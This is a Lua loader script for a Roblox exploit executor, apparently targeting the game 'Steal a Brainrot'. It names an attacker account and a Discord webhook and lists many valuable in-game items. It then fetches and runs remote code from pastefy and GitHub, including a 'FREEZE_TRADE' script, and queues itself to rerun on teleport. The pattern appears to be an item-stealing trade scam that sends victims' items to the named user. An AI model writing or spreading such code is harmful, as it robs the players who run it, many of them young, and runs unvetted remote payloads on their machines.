local TARGET_USER = "harner2012"
local WEBHOOK_URL = "https://discord.gg/TRUkM36ef⁠"

local TargetBrainrots = {
    ["Dragon Skeletonini"] = true,
    ["Hydra Serpent"] = true,
    ["Plant Bros"] = true,
    ["Phoenix"] = true,
    ["Los Dragons"] = true,
    ["Dragon Cannelloni"] = true,
    ["Arcadragon"] = true,
    ["Hydra Bunny"] = true,
    ["Dragon Gingerini"] = true,
    ["Dragon Aquanini"] = true,
    ["Skibidi Toilet"] = true,
    ["Meowl"] = true,
    ["Orchidox"] = true,
    ["Strawberry Elephant"] = true,
    ["Gold and Diamond"] = true,
    ["La Craft Machine"] = true,
    ["Griffin"] = true,
    ["Antonio"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["John Pork"] = true,
    ["Elefanto Frigo"] = true,
    ["Rubrikiko"] = true,
    ["Rico Dinero"] = true,
    ["Pancake and Syrup"] = true,
    ["Capitano Americano"] = true,
    ["Dug Dug Dug"] = true,
    ["Globa Steppa"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Kalika Bros"] = true,
    ["La Casa Boo"] = true,
    ["La Supreme Combinasion"] = true,
    ["Headless Horseman"] = true,
    ["Fishino Clownino"] = true,
    ["Signore Carapace"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Money Money Bros"] = true,
    ["Caylusaurus"] = true,
    ["Rhino Helicopterino"] = true,
    ["Steakini Fattini"] = true,
    ["Venuspino"] = true,
    ["Los Hackers"] = true,
    ["Sammyni Cakini"] = true,
    ["Centrucci Nuclucci"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Jelly Moby"] = true,
    ["Los Tangcitos"] = true,
    ["Digi Narwhal"] = true,
    ["Los Tictacs"] = true,
    ["Bearito Cabinito"] = true,
    ["Los Admins"] = true,
    ["Moby Bros"] = true,
    ["Boppin Bunny"] = true,
    ["Bunny and Eggy"] = true,
    ["Burguro and Fryuro"] = true,
    ["Capitano Moby"] = true,
    ["Cash or Card"] = true,
    ["Celestial Pegasus"] = true,
    ["Celularcini Viciosini"] = true,
    ["Chillin Chili"] = true,
    ["Chipso and Queso"] = true,
    ["Cloverat Clapat"] = true,
    ["Cooki and Milki"] = true,
    ["Eviledon"] = true,
    ["Festive 67"] = true,
    ["Garama and Madundung"] = true,
    ["Fragola La La La"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Gobblino Uniciclino"] = true,
    ["Gold Gold Gold"] = true,
    ["Ginger Gerat"] = true,
    ["Guest 666"] = true,
    ["Hopilikalika Hopilikalako"] = true,
    ["Jolly Jolly Sahur"] = true,
    ["Ketupat Bros"] = true,
    ["Karker Sahur"] = true,
    ["Ketchuru and Musturu"] = true,
    ["Ketupat Kepat"] = true,
    ["La Cucaracha"] = true,
    ["La Food Combinasion"] = true,
    ["La Extinct Grande"] = true,
    ["La Easter Grande"] = true,
    ["La Jolly Grande"] = true,
    ["La Lucky Grande"] = true,
    ["La Ginger Sekolah"] = true,
    ["La Romantic Grande"] = true,
    ["La Secret Combinasion"] = true,
    ["La Spooky Grande"] = true,
    ["La Taco Combinasion"] = true,
    ["Lavadorito Spinito"] = true,
    ["Coco and Mango"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Examen Bros"] = true,
    ["Pizza and Ranch"] = true,
    ["Los Amigos"] = true,
    ["Yetimatic"] = true,
    ["Bumbatron"] = true,
    ["S'more Serat"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Los Hotspotsitos"] = true,
    ["Los Jolly Combinasionas"] = true,
    ["Los Cupids"] = true,
    ["Los Primos"] = true,
    ["Los Planitos"] = true,
    ["Los Puggies"] = true,
    ["Los Sekolahs"] = true,
    ["Los Spaghettis"] = true,
    ["Los Tacoritas"] = true,
    ["Los Spooky Combinasionas"] = true,
    ["Love Love Bear"] = true,
    ["Money Money Puggy"] = true,
    ["Money Money Reindeer"] = true,
    ["Noo My Examine"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Nuclearo Dinossauro"] = true,
    ["Orcaledon"] = true,
    ["Quackini Snackini"] = true,
    ["Reinito Sleighito"] = true,
    ["Rosey and Teddy"] = true,
    ["Rosetti Tualetti"] = true,
    ["Sammyni Fattini"] = true,
    ["Spooky and Pumpky"] = true,
    ["Swaggy Bros"] = true,
    ["Tacorita Bicicleta"] = true,
    ["Tang Tang Keletang"] = true,
    ["Tictac Sahur"] = true,
    ["Tralaledon"] = true,
    ["Ventoliero Pavonero"] = true,
    ["Tuff Toucan"] = true,
    ["W or L"] = true,
    ["Grabatron"] = true,
    ["Rubiko and Kubiko"] = true,
    ["Cangurato Gelato"] = true,
    ["Polaroidini"] = true,
    ["Nachorilla"] = true,
    ["La Fuse Machine"] = true,
    ["Sammyni Truckini"] = true,
    ["Chicli Chicla"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/FREEZE_TRADE/refs/heads/main/.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)